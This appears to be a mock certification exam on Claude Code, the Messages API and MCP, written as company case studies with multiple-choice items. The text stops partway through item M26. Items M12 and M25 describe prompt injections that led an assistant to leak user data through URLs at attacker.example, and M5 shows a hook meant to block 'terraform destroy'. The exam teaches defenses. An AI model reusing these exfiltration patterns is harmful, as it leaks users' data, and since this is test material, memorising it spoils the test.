# 🎯 `CCDV-F` Mock Exam 14 — Verbose Reading-Pressure & Late-Dec 2026 Traps (Hard, 35 Items / 60 Minutes)

**Blueprint:** `CCDV-F v1.1` (Effective Dec 7, 2026) · **Format:** 7 Pearson VUE Split-Pane Case Studies × 5 Questions (`35` items, including `4` `Select TWO` 5-option items) · **Time Limit:** `60` minutes (`~1m42s` per item — matching real exam reading-time pressure!) · **Passing Target:** `>= 720` scaled (`~26/35` via `score_mock_exam()` in [cert_diagnostics.py](../cert_diagnostics.py))

> **Reading-Stamina & Close-Distractor Drill:** Candidate reports from December 2026 highlight two main hurdles: **(1)** half-page shared scenarios paired with `10`–`15`-line options under tight clock pressure (`70` items in `120` minutes), and **(2)** subtle integration, Claude Code CI, and MCP edge cases where every option sounds technically plausible. Read the **constraint first**, jump to the **one exhibit line** that settles it, and eliminate rule violators cleanly.

**Domain Distribution (`35` Items — Exact `v1.1` Weights):**
- **D1 Agents and Workflows (`17%`):** `6` items (`M1`, `M6`, `M11`, `M16`, `M21`, `M26`)
- **D2 Applications and Integration (`20%`):** `7` items (`M2`, `M7`, `M12`, `M17`, `M22`, `M27`, `M31`)
- **D3 Claude Code (`8%`):** `3` items (`M3`, `M13`, `M23`)
- **D4 Eval, Testing, and Debugging (`10%`):** `4` items (`M8`, `M18`, `M28`, `M32`)
- **D5 Model Selection and Optimization (`12%`):** `4` items (`M9`, `M19`, `M29`, `M33`)
- **D6 Prompt and Context Engineering (`15%`):** `5` items (`M4`, `M14`, `M24`, `M30`, `M34`)
- **D7 Security and Safety (`8%`):** `3` items (`M5`, `M15`, `M25`)
- **D8 Tools and MCP (`10%`):** `3` items (`M10`, `M20`, `M35`)

---

## Exam Questions (`M1`–`M35`)

### Case Study 1: HarborGrid CI Release Automation & Plugin Governance (`M1`–`M5`)

**Shared Context:** HarborGrid Energy operates a 95-engineer monorepo using Claude Code on developer laptops (macOS/Linux), in VS Code, and in cloud sessions launched from `claude.ai/code`, alongside a shared GitHub Actions runner fleet. Multiple CI jobs (lint, docs, and test-fix) execute headless `claude -p` runs inside the **same shared checkout directory** `/srv/ci/harborgrid`. The platform team distributes an internal plugin `grid-review` (with dependency `policy-guard` declared at `"~2.1.0"` in `plugin.json`), a side-effecting `/release` skill that tags builds and deploys to production clusters, and a `.mcp.json` configuration connecting to an authenticated HTTP Model Context Protocol (`MCP`) server.

During a December 2026 audit, five failures appeared: (1) a two-step CI workflow (`analyse` → 15-minute `test_gate` → `fix`) intermittently resumes the wrong linting conversation instead of the analysis conversation; (2) engineers running cloud sessions report that their personal `~/.claude/CLAUDE.md` preferences and formatting hook never apply even though the repository's `CLAUDE.md` loads correctly; (3) `policy-guard` patch release `2.1.6` never reaches consumers of `grid-review`; (4) Claude autonomously triggered the `/release` skill after an engineer casually wrote `"this PR looks ready to ship, nice work"`; and (5) a red-team check found an old CI helper script exiting with code `1` on forbidden `terraform destroy` calls while still allowing execution.

```json
// .claude/grid-review/plugin.json (excerpt)
{
  "name": "grid-review",
  "version": "1.8.0",
  "dependencies": [{ "name": "policy-guard", "version": "~2.1.0" }]
}
// git tags in policy-guard repo:
//   policy-guard--v2.1.4   policy-guard--v2.2.0   v2.1.6

// .claude/skills/release/SKILL.md
// ---
// name: release
// description: Run 10-step production release. Use only when requested.
// ---

// CI shared-runner snippet (/srv/ci/harborgrid)
// analyse: claude -p "Analyse failing tests" --output-format json > analysis.json
// gate:    ./run_test_gate.sh   # 15 min; other jobs run claude -p in same dir
// fix:     claude -p "Fix the failures" --continue

// .claude/hooks/block-destroy.sh
// if [[ "$cmd" == *"terraform destroy"* ]]; then
//   echo "Blocked destructive command" >&2
//   exit 1
// fi
```

**M1 (D1).** The `fix` CI step must continue the exact `analyse` conversation with its file reads and reasoning intact, while keeping the 15-minute `test_gate` job between them and allowing lint/docs jobs to run concurrently in `/srv/ci/harborgrid`. Which change solves the race condition reliably?
- A. Keep `--continue` on the `fix` step, wrap the entire `analyse` → `gate` → `fix` sequence in a host-level mutex lock that blocks all other CI jobs from running `claude -p` in `/srv/ci/harborgrid`, and release the lock after `fix` exits.
- B. Capture `session_id` from `analysis.json` emitted by `--output-format json` and pass `--resume <session_id>` to the `fix` step so it resumes that exact conversation regardless of what other jobs ran during the test gate.
- C. Merge `analyse` and `fix` into a single `claude -p` invocation that edits files immediately and runs `./run_test_gate.sh` afterward, because combining both steps eliminates the need to resume any session state.
- D. Paste the text `result` field from `analysis.json` into a brand-new `claude -p` prompt for `fix` and remove `--continue`, preserving the full original tool-call history and intermediate file reads automatically.

---

**M2 (D2).** The `policy-guard` maintainers pushed tag `v2.1.6` to fix a parsing bug, yet every installation of `grid-review` resolves `policy-guard` to `2.1.4`. Why is `2.1.6` ignored, and how should the team fix it?
- A. The tilde constraint `"~2.1.0"` matches only minor version `2.1.0` exactly unless widened to `"^2.1.0"`; change `plugin.json` to `"^2.1.0"` so `2.1.6` and `2.2.0` are both eligible for automatic download.
- B. Claude Code resolves plugin dependency ranges strictly against tags formatted as `<plugin-name>--v<version>`, so plain `v2.1.6` is skipped in favor of `policy-guard--v2.1.4`; retag using `claude plugin tag` to emit `policy-guard--v2.1.6`.
- C. Marketplace installs ignore semver dependency constraints in `plugin.json` unless engineers pass `--plugin-dir` locally; switch the team CI job to clone `policy-guard` directly and load it with `--plugin-dir`.
- D. Dependency resolution reads the `version` field inside the repository's default branch `README.md` instead of Git tags; update the documentation table on `main` to list `2.1.6` and rerun `claude plugin update`.

---

**M3 (D3).** An engineer notices that her `~/.claude/CLAUDE.md` style rules and formatting hook run normally in her local terminal and VS Code extension, but are missing when she opens a cloud session from `claude.ai/code` on the same repository (even though the repo's `CLAUDE.md` is honored). She does not want to commit personal preferences to the shared repository. What explains this behavior and what should she do?
- A. Cloud sessions run a reduced engine that supports project `CLAUDE.md` files but disables all hooks and user-level preferences; keep any workflow requiring personal formatting hooks strictly on her local terminal.
- B. Cloud sessions start from a fresh repository clone and never read `~/.claude` on her laptop; commit team-wide rules to the repository and configure her personal preferences via the cloud environment's setup script.
- C. Cloud sessions fail to synchronize `~/.claude` until the browser token refreshes; sign out of `claude.ai/code`, run `claude login` locally, and restart the cloud session to pull her laptop's user settings automatically.
- D. In cloud sessions, project `CLAUDE.md` files strictly override user-level files instead of concatenating them; remove the overlapping formatting lines from the repository's `CLAUDE.md` so her personal settings win.

---

**M4 (D6).** The platform team wants the 140-line `/release` skill to stay out of context during normal coding sessions, remain manually runnable via `/release`, and **never** be triggered autonomously by Claude when an engineer writes casual remarks like `"this looks ready to ship"`. Which change guarantees this?
- A. Expand the `description` frontmatter in `SKILL.md` to list exact allowed trigger phrases and add `"NEVER invoke unless the user explicitly commands a production release"` in uppercase, leaving the rest of the file unchanged.
- B. Move the 10-step release procedure out of `SKILL.md` into a dedicated `## Production Release` section in the root `CLAUDE.md` so Claude reads the warning on every turn before deciding whether to run it.
- C. Add `disable-model-invocation: true` to the `.claude/skills/release/SKILL.md` frontmatter so the body stays out of context and executes only when an engineer explicitly types `/release`.
- D. Convert the skill into a subagent with `tools=["Bash"]` and a system prompt warning against casual remarks, so autonomous delegation happens in an isolated context rather than the main thread.

---

**M5 (D7).** During the audit, `.claude/hooks/block-destroy.sh` printed `"Blocked destructive command"` to `stderr`, yet `terraform destroy` still executed on the runner. Which fix makes the block deterministic?
- A. Change `echo ... >&2` to write to `stdout` instead, because Claude Code only inspects `stdout` when deciding whether to cancel a tool execution inside a `PreToolUse` shell hook.
- B. Change `exit 1` to `exit 2`, because exit code `1` is treated as a non-blocking hook error that allows the tool call to proceed, whereas exit code `2` deterministically blocks execution and feeds `stderr` back to Claude.
- C. Leave `exit 1` unchanged and move the script from project `.claude/settings.json` into `.claude/settings.local.json`, because shared project settings cannot register blocking `PreToolUse` hooks.
- D. Append `terraform destroy` to the `system` prompt's forbidden-commands list and keep the hook at `exit 1` solely as an observability log for the security team to review after each run.

---

### Case Study 2: Meridian Freight Custom Loop, Context Pruning & History Slicing (`M6`–`M10`)

**Shared Context:** Meridian Freight runs two production systems built on the raw Anthropic Messages API (`claude-sonnet-5-5`). System A is a custom reconciliation agent loop executing client tools (`lookup_supplier`, `get_orders`, `save_manifest`) over `30`–`60` turn sessions. System B is a long-running customer dispatch assistant that trims `history` with a fixed slice (`history[-12:]`) whenever conversations grow past 12 messages, and runs a 200-case golden evaluation suite whenever prompts change.

Recent production logs show four issues: (1) a reconciliation run ran for `412` turns before an operator killed it because the harness only broke out of `while True:` when the literal phrase `"TASK COMPLETE"` appeared in text; (2) System B crashes with `HTTP 400 invalid_request_error: unexpected tool_use_id in tool_result blocks` right after trimming long sessions; (3) the `get_orders` tool dumps `1,850` rows across `41` columns (`~212,000` tokens) even when callers only ask for monthly totals and the 5 largest orders; and (4) System A's `lookup_supplier` cost grows `8x` across a 60-turn session while repeating `14` lookups it already performed.

```python
# System A: custom reconciliation loop
while True:
    resp = client.messages.create(model=MODEL, max_tokens=4096, tools=TOOLS, messages=msgs)
    msgs.append({"role": "assistant", "content": resp.content})
    if "TASK COMPLETE" in text_of(resp):
        break
    if resp.stop_reason == "tool_use":
        msgs.append(tool_results(resp))
    else:
        msgs.append({"role": "user", "content": "Please continue"})
# Trace: turn 7 stop_reason=end_turn "All three manifests reconciled."
#        turn 8..412 stop_reason=end_turn "Everything is already complete."

# System B: history trimming helper
MAX_MSGS = 12
def build_request(history):
    trimmed = history[-MAX_MSGS:]
    return client.messages.create(model=MODEL, max_tokens=600, tools=TOOLS, messages=trimmed)
# Error: 400 invalid_request_error: messages.0.content.0: unexpected `tool_use_id`
#        in `tool_result` blocks. Each `tool_result` must have a corresponding `tool_use`.
```

**M6 (D1).** What is the missing pattern in System A's reconciliation loop, and which change fixes the 412-turn runaway cleanly?
- A. Run the reconciliation inside a subagent with its own context and inspect only the subagent's final summary string for `"TASK COMPLETE"` before deciding whether to loop again.
- B. Continue the loop strictly while `resp.stop_reason == "tool_use"`, treat `end_turn` (and non-`tool_use` terminal reasons) as exiting the loop, and enforce a hard `MAX_TURNS` ceiling as a backstop.
- C. Trigger server-side compaction whenever `input_tokens` exceeds `100,000` and restate the `"TASK COMPLETE"` phrase in the compaction summary so the model never forgets to emit it.
- D. Keep the `else: "Please continue"` branch for `end_turn` responses so the model can finish multi-step thoughts, and add a `50`-turn cap so runaway loops cost less money.

---

**M7 (D2).** Why does System B fail with `HTTP 400` after `history` exceeds `12` messages, and how should `build_request` trim safely?
- A. `MAX_MSGS = 12` drops the system prompt from index `0`; keep the system message pinned at `history[0]` and slice `history[-11:]` so the conversation always starts with system context.
- B. Slicing blindly at `history[-12:]` can land on a `user` message containing a `tool_result` whose matching assistant `tool_use` was sliced off; trim on a complete **turn boundary** so the first kept message is plain user text with no orphaned `tool_result`.
- C. Set `tool_choice={"type": "none"}` on trimmed requests so the Messages API skips validating earlier `tool_use_id` pairings inside the historical message array.
- D. Wrap `client.messages.create(...)` in an exponential backoff retry loop and raise `MAX_MSGS` to `40`, because `HTTP 400` pairing errors occur transiently under concurrent load.

---

**M8 (D4).** *(Select TWO)* Before releasing a shortened prompt for System B, the team wants to ensure dispatch accuracy has not regressed on its `240`-case golden set (graded in code). Last quarter, two incidents involved overnight timezone cutovers. **Which TWO steps belong in the evaluation?**
- A. Run both the old prompt and the new prompt on the exact same `240`-case golden set with multiple repeated trials per case (for example, `5` trials each), and compare their pass rates and `pass^k` stability.
- B. Run the new prompt once on the golden set and ship it if its single-run pass rate matches or exceeds the historical number printed in last quarter's release report.
- C. Ask a separate Claude instance to read both prompt texts side by side and certify whether the shorter prompt preserves every instruction about overnight cutovers, without running the dataset.
- D. Add the two historical overnight timezone cutover incidents to the golden suite as permanent regression test cases that the candidate prompt must pass before rollout.
- E. Deploy the shortened prompt directly to `5%` of live dispatchers with no offline regression run and compare customer complaint counts after two weeks.

---

**M9 (D5).** On System A's `lookup_supplier` sessions, a `2,038`-token raw JSON record is returned per call, yet the agent only ever reads `abn`, `status`, and `payment_terms`. By turn `60`, per-turn input tokens reach `171,600` (`8x` growth) and `14` lookups are repeated. On a static prefix of `4,000` tokens already cached, why did input cost still explode, and what addresses the dominant driver?
- A. The `4,000`-token static prefix is expiring between turns; extend its `cache_control` TTL to `1h` (`2.0x` write cost) so the prefix stops being rewritten on every lookup.
- B. The dominant cost driver is the **growing uncached `messages` history** filled with bloated raw tool payloads; shape `lookup_supplier` to return only the 3 needed fields, clear stale tool results (`clear_tool_uses_20250919`), and use a rolling cache breakpoint / automatic caching on the growing conversation tail.
- C. Move the static cache breakpoint from the end of the system prompt to the end of the first user message so the initial dispatch question is cached alongside the system prompt.
- D. Raise `max_tokens` from `4,096` to `16,384` on every turn so the model can summarize previous supplier lookups inside its own reply instead of repeating them.

---

**M10 (D8).** How should the `get_orders(customer_id, quarter)` tool be redesigned to stop the `~212,000`-token `"prompt is too long"` crashes when analysts ask for monthly order count, monthly revenue, and the 5 largest orders?
- A. Keep returning all `1,850` rows and `41` columns, and submit the turn through the Message Batches API because batch requests allow significantly larger context windows than synchronous calls.
- B. Aggregate totals and top-5 sorting server-side inside the tool handler, return only the requested summary fields plus a row limit and pagination cursor for follow-up detail requests.
- C. Add a warning note to the tool's `description` telling Claude that `get_orders` returns huge payloads so the model chooses narrower date ranges automatically.
- D. Write all `1,850` rows into a temporary CSV file on the server and return the raw file contents wrapped inside XML tags so Claude can parse it more cleanly than JSON.

---

### Case Study 3: NorthStar Cloud Eval Calibration, Legacy Prompt Drift & Security (`M11`–`M15`)

**Shared Context:** NorthStar Cloud runs three customer-facing features: (1) a help-center assistant migrated from a 2024 model to `claude-sonnet-5-5`, whose legacy system prompt says `"CRITICAL: You MUST ALWAYS use search_help_centre before answering. NEVER answer without searching."`—now triggering searches on `96%` of simple greetings (`"thanks!"`) and doubling median latency from `2.1s` to `4.4s`; (2) a web chat widget that renders assistant Markdown (`renderMarkdown: true`, `allowImages: true`, `imageSources: ["*"]`, `sanitizeHtml: true`); and (3) a human-resources assistant exposing an MCP tool `query_hr(sql: str)` over a read-only database replica.

Additionally, NorthStar's LLM-as-judge rubric went through 9 tuning iterations on the same `60` labeled summaries (`57/60 = 95%` agreement), so the team gave it CI auto-approve authority; a week later, a `200`-case production spot check showed only `142/200 = 71%` agreement.

```json
// chat-widget.json (Markdown image exfiltration finding)
{
  "renderMarkdown": true,
  "allowImages": true,
  "imageSources": ["*"],
  "allowLinks": true,
  "sanitizeHtml": true
}
// Attacker review caused assistant to emit:
//   ![](https://tracker.attacker.example/p.png?u=Elena+Rostova)

// help-center eval (400 turns)
//   metric                         old_model   new_model
//   turns_with_search_call           61%         97%
//   greetings_with_search_call        4%         96%
//   median_latency                   2.1 s       4.4 s
```

**M11 (D1).** An internal code-review agent delegates reading a 300-page architecture index to a subagent that returns 12 findings. Ten minutes later in the same session, the engineer asks for the exact wording of clause 14 in that index (which was not in the 12 findings), and the trace shows a **brand-new** subagent re-reading all 300 pages. Which Agent SDK pattern eliminates this wasted work?
- A. Pass the 12 returned findings into the new subagent's prompt alongside the follow-up question so it does not have to inspect the index again.
- B. Instruct the first subagent to return the entire 300-page raw text to the parent agent so the parent can answer every follow-up from its own context window.
- C. **Resume the first subagent by its agent ID** within the same session so the follow-up executes against the existing subagent context containing the pages it already read.
- D. Add `"Remember every document you read for follow-up questions"` to the subagent's system prompt so subsequent invocations retain earlier file contents automatically.

---

**M12 (D2).** During a red-team exercise on NorthStar's web chat widget, an indirect prompt injection inside a customer review caused the assistant to output `![](https://tracker.attacker.example/p.png?u=Elena+Rostova)`, which the browser loaded immediately, leaking the user's name. Notice `sanitizeHtml: true` is already enabled in `chat-widget.json`. Which change blocks this exfiltration even if the model obeys the injection?
- A. Keep `imageSources: ["*"]` and add a system-prompt rule forbidding the assistant from emitting external Markdown image links.
- B. Set `allowLinks: false` in `chat-widget.json`, because clickable anchor links are what cause browsers to issue outbound HTTP GET requests containing query parameters.
- C. Restrict `imageSources` to NorthStar's own trusted CDN host allowlist so the widget refuses to fetch images from arbitrary external domains regardless of what Markdown Claude writes.
- D. Enable `sanitizeHtml: true` more aggressively on HTML `<script>` tags, because Markdown image syntax `![](url)` is already stripped by standard HTML sanitizers.

---

**M13 (D3).** NorthStar's CI pipeline calls `claude -p "Check PR" --output-format stream-json` using `.mcp.json` containing an HTTP MCP server entry with `"url": "https://mcp.northstar.example/hr"` and `"headers": {"Authorization": "Bearer ${HR_TOKEN}"}`, **omitting `"type": "http"`**. The job exits `0`, yet no HR MCP tools appear in the run. Which diagnostic event and fix resolve both the silent failure and the configuration defect?
- A. Raise `MCP_TIMEOUT` to `60000` ms so the remote HTTP server finishes negotiating before the job exits, and remove `${HR_TOKEN}` expansion in favor of a query parameter.
- B. Add `"type": "http"` to the server entry in `.mcp.json`, and configure CI to inspect the `system/init` stream event and fail loudly if `mcp_server_errors` is non-empty (such as `url_missing_type`) or the server is missing from `mcp_servers`.
- C. Pass `--bare` to `claude -p` in CI so Claude Code auto-discovers `.mcp.json` entries without requiring explicit `"type"` fields.
- D. Move the server definition out of `.mcp.json` into `.claude/settings.local.json` and commit that file so every CI runner loads it with local precedence.

---

**M14 (D6).** Why did the help-center assistant jump from `4%` to `96%` unnecessary search calls on simple greetings after upgrading to `claude-sonnet-5-5`, and which prompt revision fixes it cleanly?
- A. Newer models follow emphatic system-prompt rules much more literally; replace `"CRITICAL: You MUST ALWAYS search... NEVER answer without searching"` with calm, conditional guidance explaining when searching helps and when it is unnecessary, then rerun the regression set.
- B. Keep the `"CRITICAL: MUST ALWAYS"` wording unchanged and append `"EXCEPT for greetings, thanks, and short acknowledgements"` in capital letters, adding new exceptions whenever another false trigger appears.
- C. Keep the prompt unchanged and lower `output_config.effort` to `"low"` for all turns so the model calls fewer tools across both greetings and complex policy questions.
- D. Strip the `search_help_centre` tool definition from every request whose user message has fewer than five words, preventing greetings from ever triggering search.

---

**M15 (D7).** When testing NorthStar's HR assistant (`query_hr(sql: str)`), an employee asked `"What is Priya's salary?"` and the model generated a valid read-only `SELECT` returning another employee's compensation. Which architectural change eliminates this entire class of cross-employee data leak deterministically?
- A. Replace the open-ended `query_hr(sql)` tool with narrow, purpose-built tools (such as `get_my_leave_balance()`) that accept **no `employee_id` argument** and derive identity strictly from the authenticated server session.
- B. Add a system-prompt rule stating that `query_hr` may only query rows belonging to the currently logged-in employee and never another staff member's salary or bonus.
- C. Add a regex filter inside the MCP server that blocks SQL strings containing the exact keywords `"salary"`, `"bonus"`, or `"compensation"` before executing them.
- D. Ask a second Claude call to review each generated SQL query for cross-employee access before the MCP server runs it against the read-only replica.

---

### Case Study 4: ClearPath Learning, Eval Overfitting & Adaptive Thinking Caps (`M16`–`M20`)

**Shared Context:** ClearPath Learning runs an adaptive-thinking essay-feedback endpoint (`thinking={"type": "adaptive"}`, `output_config={"effort": "high"}`, `max_tokens=2000`), a `200`-turn-per-term student tutoring chat (almost pure dialogue with almost zero tool calls, where early syllabus constraints and standing corrections must survive), and a local `stdio` Python MCP server that serves course catalog lookups to Claude Code.

Three issues surfaced this week: (1) `4,200`-word essays return only a single truncated sentence (`stop_reason="max_tokens"`, `output_tokens=2000`) while `600`-word essays succeed (`output_tokens=1240`); (2) the local `stdio` MCP server works in unit tests, yet Claude Code marks it failed with JSON parse errors right after the first tool call; and (3) a judge model tuned through 9 revisions on `60` teacher-labeled essays hit `95%` tuning agreement but dropped to `71%` on a `200`-essay production spot check.

```python
# catalog_mcp.py (registered as transport="stdio")
from mcp.server import MCPServer
mcp = MCPServer("clearpath-catalog")

@mcp.tool()
def lookup_course(code: str) -> str:
    print(f"[INFO] looking up course {code}")   # <-- diagnostic log
    course = catalog.get(code)
    print(f"[INFO] found={bool(course)}")       # <-- diagnostic log
    return course.summary if course else "Not found"
```

**M16 (D1).** For ClearPath's `200`-turn plain-dialogue tutoring conversations (very few tool calls), where early syllabus rules and standing corrections must remain active throughout the term, which context-management strategy fits best?
- A. Enable `clear_tool_uses_20250919` with the exact same threshold used by a tool-heavy research agent so older dialogue turns are pruned once input approaches the context limit.
- B. Use **server-side compaction** (`compact_20260904`) with custom instructions specifying that the syllabus, essay prompt, and standing student corrections must be preserved in the summary replacing older turns.
- C. Truncate the oldest `100` messages whenever the window nears capacity so the most recent turns are always sent verbatim without any summarization loss.
- D. Delegate every single student question to a fresh isolated subagent and keep only the subagent's one-paragraph reply in the main tutoring conversation.

---

**M17 (D2).** On ClearPath's `4,200`-word essay feedback call (`thinking={"type": "adaptive"}`, `output_config={"effort": "high"}`, `max_tokens=2000`), responses truncate with `stop_reason="max_tokens"` and `usage.output_tokens=2000` after emitting only `"Your argument in the second section"`. What explains this and how do you fix it?
- A. `output_config.effort` is a fixed token budget that long essays exhaust before text starts; set `effort="max"` so the model gets a larger combined budget for reasoning and visible feedback.
- B. `max_tokens` is a hard cap on **thinking tokens and visible text combined**; at `effort="high"`, adaptive thinking consumes almost all `2,000` tokens on long essays, so raise `max_tokens` well above `2,000` (or lower `effort`) so visible feedback has room.
- C. The `4,200`-word essay filled the model's input context window leaving zero room for output; truncate every student essay to its first `2,000` words before sending.
- D. The model refused to grade long essays and emitted a partial fragment; detect essays over `3,000` words and route them to a fallback model with no safety filtering.

---

**M18 (D4).** After the judge achieved `57/60 (95%)` on its 9-iteration tuning set but only `142/200 (71%)` on the production spot check, what should the team conclude and do?
- A. The rubric **overfitted** to the `60` tuning examples; revoke the judge's auto-gating authority immediately, revise the rubric carefully, and validate agreement ($\kappa \ge 0.70$) on a **fresh held-out** human-labeled set before restoring gating.
- B. The `200`-essay production spot check is too noisy to overturn `9` rounds of tuning; keep gating enabled and collect `1,000` more labeled essays before making any change.
- C. The judge is merely experiencing random sampling variance; keep gating enabled, run the judge `5` times per essay, and take a majority vote across the `5` scores.
- D. Merge the `58` production disagreements directly into the original `60`-essay tuning set and keep iterating until the judge reaches `95%` on all `260` items combined, then re-enable gating with no separate holdout.

---

**M19 (D5).** ClearPath also runs a nightly batch of `40,000` unique personalized study letters submitted Friday at `18:00` and needed Monday at `09:00` (`avg input = 2,900` unique tokens, `avg output = 650` tokens, currently `$412/run` synchronously). Which change cuts cost the most with the least risk?
- A. Add `cache_control` breakpoints to each student's unique `2,900`-token input payload so repeated runs hit the prompt cache at `0.1x` input pricing.
- B. Submit the `40,000` independent letter requests through the **Message Batches API** to receive `50%` off both input and output tokens within the `24`-hour window (well ahead of the `63`-hour Monday deadline).
- C. Parallelize the synchronous requests across `16` worker threads so the job finishes in a fraction of the wall-clock time while keeping total per-token cost identical.
- D. Lower `max_tokens` from `2,048` to `300` on every request so generated letters stay short and total output token charges drop by half.

---

**M20 (D8).** Why does Claude Code report JSON parse errors on `catalog_mcp.py` right after the first `lookup_course` call even though the function returns a valid string?
- A. MCP tools running over `stdio` must return Python `dict` objects rather than plain strings; wrap `course.summary` in `{"summary": ...}` before returning.
- B. On `stdio` transport, **`stdout` is reserved exclusively for JSON-RPC protocol messages**; the two `print(...)` calls corrupt the wire stream, so diagnostics must go to `stderr` or a logging handler writing to `stderr`.
- C. `stdio` transport does not support tool functions with string parameters; switch the registration to Streamable HTTP so `code: str` arguments serialize properly.
- D. The `lookup_course` call exceeded the default `stdio` timeout; raise `MCP_TIMEOUT` in `.claude/settings.json` so the client waits for both log lines and the return value.

---

### Case Study 5: Apex Commerce Grounding, Citations & Layered Prompt Injection (`M21`–`M25`)

**Shared Context:** Apex Commerce operates an internal compliance assistant (`3` PDF policy manuals, requiring verifiable verbatim passages and `"not found"` abstention when unsupported), a public `10.5`-million-token contract library (`420` reports, `~60` revised weekly, where questions touch `1`–`4` reports), and a streaming market-brief tool using the built-in `web_search` server tool.

```python
# Compliance assistant request (returns HTTP 400)
resp = client.messages.create(
    model="claude-sonnet-5-5",
    max_tokens=1024,
    output_config={"format": {"type": "json_schema", "schema": ANSWER_SCHEMA}},
    messages=[{"role": "user", "content": [
        {"type": "document", "source": {"type": "file", "file_id": F1}, "citations": {"enabled": True}},
        {"type": "document", "source": {"type": "file", "file_id": F2}, "citations": {"enabled": True}},
        {"type": "text", "text": question},
    ]}],
)

# Market-brief loop stopping prematurely on pause_turn
while True:
    resp = client.messages.create(model=MODEL, max_tokens=8000, tools=[WEB_SEARCH], messages=msgs)
    if resp.stop_reason == "tool_use":
        msgs += [{"role": "assistant", "content": resp.content}, {"role": "user", "content": run_client_tools(resp)}]
        continue
    return final_text(resp)
# Trace: 10 server_tool_use blocks (web_search), stop_reason="pause_turn", output_tokens=1912
```

**M21 (D1).** Apex's market-brief loop terminates early on broad topics with `stop_reason="pause_turn"` after `10` `web_search` calls and `1,912` of `8,000` output tokens. How should the loop continue the paused server-side tool loop?
- A. Append `resp.content` as an `assistant` message followed by a synthetic `user` message saying `"Please continue"`, then resend with the same `tools`.
- B. Append `resp.content` **unchanged** as an `assistant` message with **no `user` message after it**, then resend the request with the same `tools` so the server loop resumes where it paused.
- C. Raise `max_tokens` from `8,000` to `32,000` and resend the original request from scratch, because `pause_turn` signals that the output token limit was exhausted.
- D. Execute the pending `web_search` queries manually inside `run_client_tools(resp)` using an external search API and return them as client `tool_result` blocks.

---

**M22 (D2).** In a streaming newsroom client on Apex's platform, a response began with `HTTP 200 OK`, emitted `412` characters of `text_delta`, and then emitted `event: error` with `{"type": "overloaded_error"}`. The SDK client had `max_retries=3`, yet it surfaced `APIStatusError (status_code=200)` and froze the UI panel. Which fix handles mid-stream error events correctly?
- A. Raise `max_retries` to `5`, because the Anthropic SDK automatically retries `overloaded_error` events that arrive inside an already-opened SSE stream once `max_retries >= 5`.
- B. Catch `APIConnectionError` instead of `APIStatusError`, because mid-stream overload events always raise `APIConnectionError` inside the Python SDK.
- C. Check for `HTTP 529` in the initial response headers before opening the stream, because overloaded errors are guaranteed to be signaled before `HTTP 200` starts streaming.
- D. Branch explicitly on the **`overloaded_error` event type** (not HTTP status `200`), discard the incomplete partial text buffer, and retry the full request with exponential backoff and jitter.

---

**M23 (D3).** Apex Commerce wants to onboard `40` engineers to a shared remote MCP server (`https://mcp.apex.example/commerce`) without committing secrets to Git. Currently one engineer ran `claude mcp add --transport http apex https://mcp.apex.example/commerce`, and teammates who cloned the repo cannot see it. Which command and configuration share it safely?
- A. Re-run with `--scope user` and commit the engineer's `~/.claude.json` file into the repository root so teammates inherit the exact MCP server entry.
- B. Re-run with **`--scope project`** to generate a committable `.mcp.json` file, commit `.mcp.json` to the repo, and reference the credential via `${APEX_MCP_TOKEN}` environment-variable interpolation.
- C. Add the server definition under `mcpServers` in `.claude/settings.local.json` and commit that file along with the shared workspace token so CI and teammates load it immediately.
- D. Leave the command in the default scope and ask teammates to wait for auto-sync, because local-scope MCP servers propagate automatically when teammates pull `main`.

---

**M24 (D6).** Why does the compliance assistant request return `HTTP 400`, and which redesign satisfies the requirement that every factual claim carry a **platform-verified verbatim passage** (not model-typed quotes) plus `"not found"` abstention?
- A. `citations={"enabled": True}` is incompatible with `output_config.format` (structured JSON) in the same request; keep `citations` enabled on both documents, remove `output_config.format`, and instruct Claude to reply `"not found"` when no passage supports the answer.
- B. Disable `citations` on both documents, keep `output_config.format`, and add a `quoted_passage` string field plus `not_found: bool` so Claude types the exact quote directly into JSON.
- C. Keep `output_config.format` and enable `citations` on only `F1` (the most relevant PDF), because the API only rejects enabling citations on multiple documents simultaneously.
- D. Keep `output_config.format` unchanged and convert both PDFs into `search_result` text blocks with `citations={"enabled": True}`, because the JSON-schema restriction applies only to `document` blocks.

---

**M25 (D7).** *(Select TWO)* A supplier-support agent must answer questions using `order_history` and fetch notices from **exactly three** regulator websites via `fetch_url(url)`. A red-team prompt embedded in a supplier message tricked the agent into calling `fetch_url("https://attacker.example/leak?h=PO-88121...")`. Which **TWO** controls best defend the system without breaking legitimate support work?
- A. Enforce a strict **domain allowlist** of the three regulator hostnames inside the `fetch_url` handler in Python so outbound requests to any other domain are refused regardless of what the model emits.
- B. Add a system-prompt rule with two few-shot examples forbidding the model from ever placing order IDs inside URLs or obeying verification requests from suppliers.
- C. Move `order_history` out of the agent completely so human agents manually answer every customer question involving orders.
- D. Log every `fetch_url` call to an audit table for the security team to review at the end of each week.
- E. Process untrusted supplier messages and fetched regulator pages inside a **delimited, data-labeled context** (or tool-less quarantine subagent) with least-privilege scoping so injected instructions never receive privileged authority.

---

### Case Study 6: CivicBank Model Migration, Compaction Loss & Cost Triage (`M26`–`M30`)

**Shared Context:** CivicBank runs a `600`-case regression suite across four claim categories before migrating its claims assistant from a model retiring on `2027-02-28` to a newer snapshot. It also runs an internal nightly refactoring agent (`Claude Agent SDK`, `setting_sources=["project"]`) where `/legacy/interlocks` must never be modified without engineering-manager approval, and a `12,000`-item nightly product-description batch (`style_guide.md` = `6,200` tokens shared prefix, submitted at `01:00`, deadline `07:00`).

```text
// CivicBank 600-case regression suite (storm season starts January!)
//   segment              cases   current_model   new_model
//   overall pass rate     600         91%            93%
//   storm damage          100         96%            84%   <-- REGRESSION!
//   theft                 150         90%            95%
//   accidental damage     200         89%            94%
//   other                 150         91%            95%

// Refactoring agent trace:
//   09:02       user: "Refactor scheduler. Never modify /legacy/interlocks."
//   09:02-10:58 214 tool calls (0 in /legacy/interlocks)
//   10:58       system subtype=compact_boundary
//   11:06       tool_use Edit file_path=/legacy/interlocks/valve_guard.py
```

**M26 (D1).** Why did the refactoring agent obey `"Never modify /legacy/interlocks"` for nearly two hours and then suddenly edit `/legacy/interlocks/valve_guard.py` at `11:06`, and which fix prevents this permanently?
- A. The instruction lost attention weight gradually; resend `"Never modify /legacy/interlocks"` as a new user message after every `50` tool calls so it always stays near the bottom of the context window.
